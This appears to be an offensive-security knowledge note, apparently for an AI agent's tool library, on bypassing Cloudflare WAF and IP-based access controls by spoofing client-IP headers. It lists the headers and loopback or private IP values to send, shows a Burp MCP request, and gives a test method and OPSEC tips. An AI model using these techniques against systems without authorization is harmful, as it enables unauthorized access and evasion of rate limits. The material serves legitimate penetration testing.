---
title: Cloudflare WAF header spoofing bypass
slug: cf-waf-header-spoof
tags: [cloudflare, waf-bypass, headers, ip-spoof, whitelist]
date_learned: 2026-12-16
triggers:
  - cloudflare header bypass
  - X-Forwarded-For bypass
  - True-Client-IP
  - CF-Connecting-IP spoof
  - ip whitelist bypass
  - waf header spoof
---

## What
Some Cloudflare-protected applications trust client-supplied IP headers for
access control or WAF rule whitelisting. Spoofing these headers can bypass
IP-based WAF rules, rate limits, or access restrictions.

## Mechanism (why it works)
Cloudflare sets `CF-Connecting-IP` and `True-Client-IP` headers with the real
client IP, and passes `X-Forwarded-For` with the client IP prepended. However,
some applications or origin server configurations read these headers directly
from the request rather than trusting only Cloudflare's values. If the app checks
`X-Forwarded-For` or `X-Real-IP` without verifying the request came from CF,
a spoofed header value is trusted.

## When to use
- WAF has IP-based whitelist rules (internal IPs bypass WAF)
- Rate limiting is IP-based and you're getting rate limited
- Access control checks are based on client IP headers
- Testing whether the app trusts forwarded headers for security decisions

## Steps / Commands / Code

```bash
# Standard header set to test (add ALL to request):
X-Originating-IP: 127.0.0.1
X-Forwarded-For: 127.0.0.1
X-Remote-Addr: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Forwarded: for=127.0.0.1

# Burp MCP example:
mcp__burp__send_http2_request(
    headers={
        "X-Forwarded-For": "127.0.0.1",
        "X-Real-IP": "127.0.0.1",
        "True-Client-IP": "127.0.0.1",
        "CF-Connecting-IP": "127.0.0.1",
        "X-Originating-IP": "127.0.0.1",
        "User-Agent": "Mozilla/5.0 ...",
        "Accept": "text/html"
    },
    ...
)

# Test with internal/private ranges:
# 127.0.0.1, 10.0.0.1, 172.16.0.1, 192.168.1.1
# ::1 (IPv6 loopback)

# Also try the target's own IP:
# If origin is 203.0.113.42, try X-Forwarded-For: 203.0.113.42
```

### Testing methodology
```
1. Send baseline request WITHOUT spoofed headers
2. Send same request WITH all spoofed headers (127.0.0.1)
3. Compare: status code, response body, WAF behavior
4. If different → try each header individually to find which one is trusted
5. If status changed from 403 to 200 → WAF is using the header for IP filtering
6. If rate-limit headers change → rate limiting is using the header
```

## Gotchas & detection/OPSEC notes
- **Cloudflare overwrites** `CF-Connecting-IP` and `True-Client-IP` with the real
  client IP — these spoofs only work if the origin server processes the request
  BEFORE Cloudflare overwrites them, or if the app reads a different header
  that CF doesn't overwrite (like `X-Real-IP` or `X-Client-IP`).
- **X-Forwarded-For** is append-only: Cloudflare prepends the real IP. The app
  must be reading the wrong (last) entry for the spoof to work.
- Well-configured apps use `request()->ip()` which in Laravel reads
  `CF-Connecting-IP` from Cloudflare (set in `TrustProxies` middleware).
- These techniques are more effective when you've found the origin IP and can
  connect directly, bypassing Cloudflare entirely.
- Sending spoofed `CF-Connecting-IP` through Cloudflare itself is typically
  harmless since CF overwrites it — but it's worth testing because middleware
  ordering bugs exist.

## Related
- [[cf-origin-ip-discovery]]
- [[cf-waf-bypass-payloads]]
- [[cf-waf-sqli-path-bypass]]
